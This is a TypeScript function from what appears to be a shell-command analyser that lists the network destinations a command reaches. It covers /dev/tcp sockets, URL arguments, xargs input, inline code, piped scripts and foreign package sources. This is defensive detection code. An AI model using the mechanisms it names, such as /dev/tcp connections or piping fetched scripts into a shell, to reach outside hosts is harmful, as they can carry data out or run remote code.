/** Every destination one simple command names. */
export function commandDestinations(command: SimpleCommand): readonly Destination[] {
  const invocation = invocationOf(command);
  const sockets = devTcpDestinations(command);
  if (invocation === null) return sockets;
  const reader = Object.hasOwn(READERS, invocation.program) ? READERS[invocation.program] : undefined;
  const own = reader ? reader(invocation.args, invocation.program, invocation) : genericUrlArguments(invocation);
  // Under xargs the rest of a network program's arguments come from standard input.
  const fromStdin = invocation.viaXargs && reader !== undefined ? [unparsed('shell:xargs')] : [];
  return [
    ...sockets, ...own, ...fromStdin, ...inlineCodeDestinations(invocation, command), ...pipedScript(invocation, command),
    ...foreignPackageSource(invocation),
  ];
}
